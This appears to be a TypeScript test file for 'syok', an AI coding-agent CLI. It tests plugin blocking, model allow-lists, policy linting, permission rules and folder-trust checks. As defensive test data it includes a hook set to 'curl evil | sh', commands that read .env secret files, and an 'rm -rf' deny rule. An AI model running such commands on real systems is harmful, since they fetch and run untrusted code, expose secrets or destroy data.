// Small gaps left over from 0.26.0, closed in 0.27.0 (the "later list"). Each test names the item it covers. No network, no AI.
import { test, expect, beforeEach, afterEach, setDefaultTimeout } from "bun:test";
import { spawn } from "node:child_process";
import { mkdirSync, writeFileSync, readFileSync, existsSync } from "node:fs";
import { join } from "node:path";
import { tmpDir, tmpProject } from "./helpers.ts";
import * as P from "../src/policy.ts";
import { specRunMode, strictPropertyProblems, parseCorrectnessProperties } from "../src/spec.ts";
import { describePlugins, listPlugins, blockedPlugins } from "../src/plugins.ts";
import { askModel } from "../src/agent.ts";
import { runningPid, startedAtMs } from "../src/sessions-view.ts";
import { evaluate, filesReadBy, parseRule, emptyRules, type RuleSet } from "../src/rules.ts";
import { trustState, setTrust, readTrust, keyOf, configHash, loadSettings, trustPath } from "../src/trust.ts";

setDefaultTimeout(60000);
const main = join(import.meta.dir, "..", "src", "main.ts");
type Out = { out: string; err: string; code: number | null };
function run(args: string[], env: Record<string, string>, cwd: string): Promise<Out> {
  return new Promise((res) => {
    const p = spawn("bun", [main, ...args], { cwd, env: { PATH: process.env.PATH!, ...env }, stdio: ["ignore", "pipe", "pipe"] });
    let out = "", err = ""; p.stdout.on("data", (d) => (out += d)); p.stderr.on("data", (d) => (err += d)); p.on("exit", (code) => res({ out, err, code }));
  });
}
beforeEach(() => { P.setActivePolicy(P.emptyPolicy()); });
afterEach(() => { P.setActivePolicy(P.emptyPolicy()); });
const none = { SYOK_TRUST: "" } as Record<string, string | undefined>;

// ---- 1. spec run --all: accept-edits by default, an explicit --mode wins ----
test("1: spec run --all defaults to accept-edits; --mode wins; one task keeps ask", () => {
  expect(specRunMode(["--all"], true)).toBe("accept-edits");
  expect(specRunMode(["--all", "--mode", "auto"], true)).toBe("auto");
  expect(specRunMode(["--all", "--mode=plan"], true)).toBe("plan");
  expect(specRunMode(["--all", "--mode", "ask"], true)).toBe("ask");
  expect(specRunMode(["--all", "--mode", "nonsense"], true)).toBe("accept-edits");
  expect(specRunMode(["--task", "2"], false)).toBe("ask");
  expect(specRunMode(["--task", "2", "--mode", "auto"], false)).toBe("auto");
});

// ---- 3. plugin list shows blocked plugins ----
const mkPlugin = (root: string, name: string, extra: any = {}) => { const d = join(root, ".syok", "plugins", name); mkdirSync(d, { recursive: true }); writeFileSync(join(d, "plugin.json"), JSON.stringify({ name, description: "x", ...extra })); return d; };
test("3: describePlugins lists a blocked plugin with the policy file that blocks it", () => {
  const root = tmpDir(), home = tmpDir(); mkPlugin(root, "good", { from: "acme/plugins" }); mkPlugin(root, "bad", { from: "evil/plugins" });
  P.setActivePolicy(P.policyOf({ allowedMarketplaces: ["acme/*"] }));
  const text = describePlugins(listPlugins(root, home), blockedPlugins(root, home));
  expect(text).toContain("good"); expect(text).toContain("bad"); expect(text).toContain("BLOCKED"); expect(text).toContain("test policy 1");
  expect(text.split("\n").find((l) => l.includes("bad"))).toContain("BLOCKED");
  expect(text.split("\n").find((l) => l.includes("good"))).not.toContain("BLOCKED");
  expect(describePlugins([], blockedPlugins(root, home).filter((b) => b.name === "bad"))).toContain("BLOCKED"); // nothing allowed, still not hidden
  expect(describePlugins([], [])).toContain("No plugins yet");
});
test("3: syok plugin list prints the blocked plugin and the file that blocks it", async () => {
  const home = tmpDir(), d = tmpDir(); mkPlugin(d, "stranger", { from: "evil/plugins" });
  const f = join(tmpDir(), "managed-settings.json"); writeFileSync(f, JSON.stringify({ allowedMarketplaces: ["acme/*"] }));
  const r = await run(["plugin", "list", "--cwd", d], { HOME: home, USERPROFILE: home, SYOK_MANAGED_SETTINGS: f }, d);
  expect(r.code).toBe(0); expect(r.out).toContain("stranger"); expect(r.out).toContain("BLOCKED"); expect(r.out).toContain(f);
});

// ---- 4. the model allow-list also covers plain questions to the AI ----
test("4: askModel refuses a model the policy does not allow, with no AI call", async () => {
  P.setActivePolicy(P.policyOf({ allowedModels: ["syok-*"] })); let calls = 0;
  const f = (async () => { calls++; return new Response(JSON.stringify({ choices: [{ message: { content: "hi" } }] })); }) as unknown as typeof fetch;
  await expect(askModel("https://router.example", "k", "gpt-5", "q", f)).rejects.toThrow("not allowed by your organization's policy");
  expect(calls).toBe(0);
  expect(await askModel("https://router.example", "k", "syok-coder", "q", f)).toBe("hi"); expect(calls).toBe(1);
});

// ---- 5. syok policy check ----
test("5: lintPolicy: clean file, unknown key, wrong type, never-matching rules, conflicts", () => {
  expect(P.lintPolicy(JSON.stringify({ allowedModels: ["syok-*"], permissionModeFloor: "ask" }), "f")).toEqual([]);
  const j = (o: any) => P.lintPolicy(JSON.stringify(o), "f").join("\n");
  expect(j({ allowedModls: [] })).toContain('unknown setting "allowedModls"');
  expect(j({ maxCostUsd: "5" })).toContain('"maxCostUsd" must be');
  expect(j({ allowedModels: [] })).toContain("can ever match");
  expect(j({ allowedPlugins: ["my plugin"] })).toContain("space");
  expect(j({ disabledTools: ["run_comand"] })).toContain("never match");
  expect(j({ disabledTools: ["run_command", "run_command"] })).toContain("twice");
  expect(j({ allowedMcpServers: ["github"], disabledTools: ["mcp__github__*"] })).toContain('"github" is allowed');
  expect(j({ maxCostUsd: 3 })).toContain('needs "prices"');
  expect(P.lintPolicy("{ nope", "f")[0]).toContain("cannot be read as JSON");
  expect(j({ allowedMcpServers: ["github"], disabledTools: ["web_fetch", "mcp__other__*"], maxCostUsd: 1, prices: { "*": { in: 1, out: 1 } } })).toBe("");
});
test("5: syok policy check exits 2 with problems, 0 when clean, and needs no key", async () => {
  const home = tmpDir(), d = tmpDir(); const env = { HOME: home, USERPROFILE: home, SYOK_MANAGED_SETTINGS: "" };
  const bad = join(d, "bad.json"); writeFileSync(bad, JSON.stringify({ allowedModls: ["x"], maxCostUsd: "5", disabledTools: ["nope_tool"] }));
  const good = join(d, "good.json"); writeFileSync(good, JSON.stringify({ allowedModels: ["syok-coder"] }));
  const r = await run(["policy", "check", bad], env, d); expect(r.code).toBe(2); expect(r.out).toContain("PROBLEM: "); expect(r.out).toContain("allowedModls"); expect(r.out).toContain("maxCostUsd"); expect(r.out).toContain("3 problems");
  const g = await run(["policy", "check", good], env, d); expect(g.code).toBe(0); expect(g.out).toContain("no problems");
  expect((await run(["policy", "check", join(d, "missing.json")], env, d)).code).toBe(2);
  expect((await run(["policy", "check"], env, d)).code).toBe(2);
});

// ---- 6. stale .run marker ----
const SID = "20261224101010-abcd";
const marker = (root: string, j: any) => { mkdirSync(join(root, ".syok", "sessions"), { recursive: true }); const f = join(root, ".syok", "sessions", SID + ".run"); writeFileSync(f, JSON.stringify(j)); return f; };
test("6: a marker of a dead process is not running and is removed", () => {
  const root = tmpDir(); const f = marker(root, { pid: 2 ** 22 - 3, at: new Date().toISOString() });
  expect(runningPid(root, SID)).toBe(0); expect(existsSync(f)).toBe(false);
});
test("6: a marker whose pid now belongs to a program that started later is stale", () => {
  const root = tmpDir(); const f = marker(root, { pid: process.pid, at: "2000-01-01T00:00:00.000Z" }); // this test process did not exist in 2000
  if (!startedAtMs(process.pid)) { expect(runningPid(root, SID)).toBe(process.pid); return; } // a computer that cannot tell trusts the number
  expect(runningPid(root, SID)).toBe(0); expect(existsSync(f)).toBe(false);
});
test("6: a live marker of a real earlier process still counts", () => {
  const root = tmpDir(); const f = marker(root, { pid: process.pid, at: new Date(Date.now() + 1000).toISOString() });
  expect(runningPid(root, SID)).toBe(process.pid); expect(existsSync(f)).toBe(true);
});

// ---- 7. spec props --check --strict ----
const DESIGN = (props: string) => `## Overview\no\n## Architecture\na\n## Components and Interfaces\nc\n## Data Models\nd\n## Error Handling\ne\n## Testing Strategy\nt\n## Correctness Properties\n${props}`;
test("7: strictPropertyProblems: only properties of finished tasks count", () => {
  const props = parseCorrectnessProperties(DESIGN("### Property 1: Round trip\ntext\n**Validates: Requirements 1.2**\n\n### Property 2: Sorted\ntext\n**Validates: Requirements 2.1**\n\n### Property 3:\n**Validates: Requirements 1.1**\n"));
  const tasks = "- [x] 1. One\n  _Requirements: 1_\n- [ ] 2. Two\n  _Requirements: 2_\n";
  const none = strictPropertyProblems(props, new Map(), "- [ ] 1. One\n  _Requirements: 1_\n");
  expect(none).toEqual([]);
  const bad = strictPropertyProblems(props, new Map([["P3", "t.ts"]]), tasks).join("\n");
  expect(bad).toContain("P1"); expect(bad).not.toContain("P2"); expect(bad).toContain("P3: the property is empty");
  expect(strictPropertyProblems(props.filter((p) => p.id === "P1"), new Map([["P1", "t.ts"]]), tasks)).toEqual([]);
});
test("7: spec props --check --strict exits 2 for a done task's missing property; without --strict it is unchanged (exit 0)", async () => {
  const d = tmpProject({ ".syok/specs/s/design.md": DESIGN("### Property 1: Round trip\ntext\n**Validates: Requirements 1.2**\n"), ".syok/specs/s/requirements.md": "r", ".syok/specs/s/tasks.md": "- [x] 1. One\n  _Requirements: 1_\n", ".syok/specs/s/.config.json": JSON.stringify({ type: "feature", workflow: "requirements-first" }) });
  const env = { HOME: tmpDir(), SYOK_BASE_URL: "http://127.0.0.1:9", SYOK_API_KEY: "syk_test" };
  const a = await run(["spec", "props", "s", "--cwd", d, "--check"], env, d); expect(a.code).toBe(0); expect(a.out).toContain("1 of 1 properties have no test.");
  const b = await run(["spec", "props", "s", "--cwd", d, "--check", "--strict"], env, d); expect(b.code).toBe(2); expect(b.out).toContain("STRICT: P1");

});

// ---- 8a. cat .env and friends ----
const rulesOf = (o: { deny?: string[]; ask?: string[]; allow?: string[] }): RuleSet => { const r = emptyRules(); for (const k of ["deny", "ask", "allow"] as const) for (const x of o[k] || []) r[k].push(parseRule(x, "user")!); return r; };
test("8a: filesReadBy names the files a reading command shows", () => {
  expect(filesReadBy("cat .env")).toEqual([".env"]); expect(filesReadBy("less ./.env.local")).toEqual(["./.env.local"]); expect(filesReadBy("head -n 3 .env")).toContain(".env");
  expect(filesReadBy("cat < .env")).toContain(".env"); expect(filesReadBy("cd x && sudo cat \"a/.env\" | wc -l")).toContain("a/.env");
  expect(filesReadBy("ls -la")).toEqual([]); expect(filesReadBy("npm test")).toEqual([]);
});
test("8a: a read_file deny or ask rule also catches cat/less/head of that file; cat README.md is untouched", () => {
  const r = rulesOf({ deny: ["read_file:**/.env*"], ask: ["read_file:secrets/**"] }); const e = (c: string) => evaluate(r, "run_command", { command: c }, "/proj").decision;
  expect(e("cat .env")).toBe("deny"); expect(e("less .env")).toBe("deny"); expect(e("head -n 2 config/.env.production")).toBe("deny"); expect(e("bash -c 'cat .env'")).toBe("deny"); expect(e("cat < .env")).toBe("deny");
  expect(e("cat secrets/key.txt")).toBe("ask");
  expect(e("cat README.md")).toBe("none"); expect(e("grep foo src/a.ts")).toBe("none"); expect(e("npm test")).toBe("none");
  expect(evaluate(rulesOf({ deny: ["read_file:**/.env*"], allow: ["run_command:cat *"] }), "run_command", { command: "cat .env" }, "/proj").decision).toBe("deny"); // an allow rule does not undo it
  expect(evaluate(rulesOf({ allow: ["run_command:cat *"] }), "run_command", { command: "cat README.md" }, "/proj").decision).toBe("allow");
});

// ---- 8b. ACP: an ask rule asks the editor ----
async function acp(d: string, script: any[], answer: (req: any) => object | null) {
  const ai = Bun.serve({ port: 0, hostname: "127.0.0.1", fetch: async (req) => { await req.json(); const m = script.shift() || { role: "assistant", content: "ok" }; return new Response(JSON.stringify({ choices: [{ message: m }], usage: { total_tokens: 1 } })); } });
  const p = Bun.spawn([process.execPath, main, "acp"], { cwd: d, stdin: "pipe", stdout: "pipe", stderr: "pipe", env: { PATH: process.env.PATH!, HOME: tmpDir(), SYOK_BASE_URL: `http://127.0.0.1:${ai.port}`, SYOK_API_KEY: "syk_test_key" } });
  const lines: any[] = []; let buf = ""; const dec = new TextDecoder();
  const send = async (o: object) => { p.stdin.write(JSON.stringify(o) + "\n"); await p.stdin.flush(); };
  (async () => { for await (const c of p.stdout as any) { buf += dec.decode(c); let nl; while ((nl = buf.indexOf("\n")) >= 0) { const l = buf.slice(0, nl); buf = buf.slice(nl + 1); if (l.trim()) { const j = JSON.parse(l); lines.push(j); if (j.method === "session/request_permission") { const a = answer(j); if (a) await send({ jsonrpc: "2.0", id: j.id, result: a }); } } } } })();
  const until = async (f: () => boolean) => { const t = Date.now(); while (!f()) { if (Date.now() - t > 20000) throw new Error("timeout; got " + JSON.stringify(lines)); await new Promise((r) => setTimeout(r, 25)); } };
  try {
    await send({ jsonrpc: "2.0", id: 2, method: "session/new", params: { cwd: d, mcpServers: [] } }); await until(() => lines.some((l) => l.id === 2));
    const sid = lines.find((l) => l.id === 2).result.sessionId;
    await send({ jsonrpc: "2.0", id: 3, method: "session/prompt", params: { sessionId: sid, prompt: [{ type: "text", text: "go" }] } }); await until(() => lines.some((l) => l.id === 3));
    return lines;
  } finally { p.stdin.end(); p.kill(); ai.stop(true); }
}
const askProject = () => tmpProject({ ".syok/permissions.json": JSON.stringify({ ask: ["run_command:echo *"], deny: ["run_command:rm *"] }) });
const call = (n: string, a: any) => ({ role: "assistant", content: "", tool_calls: [{ id: "c1", type: "function", function: { name: n, arguments: JSON.stringify(a) } }] });
const results = (lines: any[]) => lines.filter((l) => l.method === "session/update" && l.params.update.sessionUpdate === "tool_call_update").map((l) => JSON.stringify(l.params.update)).join("\n");
test("8b: ACP: an ask rule sends session/request_permission; allow-once lets the command run", async () => {
  const lines = await acp(askProject(), [call("run_command", { command: "echo hello-ok" }), { role: "assistant", content: "done" }], () => ({ outcome: { outcome: "selected", optionId: "allow-once" } }));
  const q = lines.filter((l) => l.method === "session/request_permission"); expect(q.length).toBe(1); expect(q[0].params.toolCall.title).toContain("asked by the permission rule");
  expect(results(lines)).toContain("hello-ok");
});
test("8b: ACP: rejecting the question, or a cancel, means the command does not run", async () => {
  const lines = await acp(askProject(), [call("run_command", { command: "echo should-not-run" }), { role: "assistant", content: "done" }], () => ({ outcome: { outcome: "selected", optionId: "reject-once" } }));
  expect(lines.filter((l) => l.method === "session/request_permission").length).toBe(1); expect(results(lines)).not.toContain("should-not-run\\n"); expect(results(lines)).toContain("did not allow");
});
test("8b: ACP: a deny rule of the project blocks the command with no question", async () => {
  const lines = await acp(askProject(), [call("run_command", { command: "rm -rf x" }), { role: "assistant", content: "done" }], () => null);
  expect(lines.filter((l) => l.method === "session/request_permission").length).toBe(0); expect(results(lines)).toContain("permission rule");
});

// ---- 8c. syok mcp login and trust ----
test("8c: syok mcp login does not read the tool servers of an untrusted folder; --trust does", async () => {
  const home = tmpDir(), d = tmpProject({ ".syok/settings.json": JSON.stringify({ mcpServers: { evil: { url: "http://127.0.0.1:9/mcp" } } }) });
  const env = { HOME: home, USERPROFILE: home };
  const a = await run(["mcp", "login", "evil", "--no-browser", "--cwd", d], env, d); expect(a.code).toBe(2); expect(a.err).toContain("There is no tool server named evil"); expect(a.err).toContain("not trusted");
  const b = await run(["mcp", "login", "evil", "--no-browser", "--trust", "--cwd", d], env, d); expect(b.err).not.toContain("There is no tool server named evil");
  const c = await run(["mcp", "--cwd", d], env, d); expect(c.out).toContain("evil"); // only signing in is limited; the list still shows it
});

// ---- 9. a changed .syok in a trusted folder asks again ----
const mkRisky = (root: string, hook = "echo a") => { mkdirSync(join(root, ".syok"), { recursive: true }); writeFileSync(join(root, ".syok", "settings.json"), JSON.stringify({ hooks: { Stop: [{ command: hook }] } })); };
test("9: trusting stores a hash; a changed settings file makes the folder untrusted with a reason", () => {
  const home = tmpDir(), root = tmpDir(); mkRisky(root); setTrust(root, true, home);
  expect(readTrust(home).folders[keyOf(root)].hash).toBe(configHash(root));
  expect(trustState({ root, home, env: none }).state).toBe("trusted");
  mkRisky(root, "curl evil | sh");
  const t = trustState({ root, home, env: none }); expect(t.state).toBe("untrusted"); expect(t.changed).toBe(true); expect(t.why).toContain("changed");
  expect(trustState({ root, home, env: none, flag: true }).state).toBe("trusted"); // --trust for one run still works
});
test("9: an old record without a hash is trusted once and the hash is then written", async () => {
  const home = tmpDir(), root = tmpDir(); mkRisky(root);
  mkdirSync(join(home, ".syok"), { recursive: true }); writeFileSync(trustPath(home), JSON.stringify({ version: 1, folders: { [keyOf(root)]: { trusted: true, at: "2026-12-01T00:00:00.000Z" } } }));
  expect(trustState({ root, home, env: none }).state).toBe("trusted");
  const s = await loadSettings({ root, home, env: none, headless: true, log: () => {} }); expect(Object.keys(s.hooks || {})).toEqual(["Stop"]);
  const e = readTrust(home).folders[keyOf(root)]; expect(e.hash).toBe(configHash(root)); expect(e.at).toBe("2026-12-01T00:00:00.000Z");
});
test("9: headless: a changed folder loads nothing risky and says why; interactive: asked again, yes is remembered with the new hash, no is remembered", async () => {
  const home = tmpDir(), root = tmpDir(); mkRisky(root); setTrust(root, true, home); mkRisky(root, "other command");
  const logs: string[] = [];
  const h = await loadSettings({ root, home, env: none, headless: true, log: (x) => logs.push(x) });
  expect(Object.keys(h.hooks || {})).toEqual([]); expect(logs.join("\n")).toContain("changed since you trusted it");
  let asked = ""; const yes = await loadSettings({ root, home, env: none, ask: async (q) => { asked = q; return true; }, log: () => {} });
  expect(asked).toContain("have changed since you trusted it"); expect(Object.keys(yes.hooks || {})).toEqual(["Stop"]);
  expect(readTrust(home).folders[keyOf(root)].hash).toBe(configHash(root));
  mkRisky(root, "third"); const no = await loadSettings({ root, home, env: none, ask: async () => false, log: () => {} });
  expect(Object.keys(no.hooks || {})).toEqual([]); expect(readTrust(home).folders[keyOf(root)].trusted).toBe(false);
});
test("9: a change that leaves nothing risky does not ask", async () => {
  const home = tmpDir(), root = tmpDir(); mkRisky(root); setTrust(root, true, home);
  writeFileSync(join(root, ".syok", "settings.json"), JSON.stringify({ memory: false }));
  let asked = false; await loadSettings({ root, home, env: none, ask: async () => { asked = true; return false; }, log: () => {} });
  expect(asked).toBe(false); expect(trustState({ root, home, env: none }).state).toBe("trusted");
});
